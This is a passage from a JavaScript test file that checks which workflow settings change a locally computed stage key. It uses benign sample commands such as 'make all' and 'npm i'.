  assert.equal(local({ ...wf, PENDULUM_SETUP: "make all" }), local(wf), "the runner's setup is no local stage's");
  assert.equal(local({ ...wf, PENDULUM_MAX_USD: "3" }), local(wf), "no other setting moves it");
  assert.notEqual(local({ ...wf, PENDULUM_LOCAL_SETUP: "touch ok" }), local(wf));
  assert.notEqual(local({ ...wf, PENDULUM_INSTALL: "npm i" }), local(wf));
  assert.notEqual(local(wf, { PENDULUM_LOCAL_VALIDATION: "npm run unit" }), local(wf), "this machine's validation is the stage's");
  assert.ok(HOT_SETTINGS.includes("PENDULUM_LOCAL_SETUP") && HOT_SETTINGS.includes("PENDULUM_INSTALL"));
});
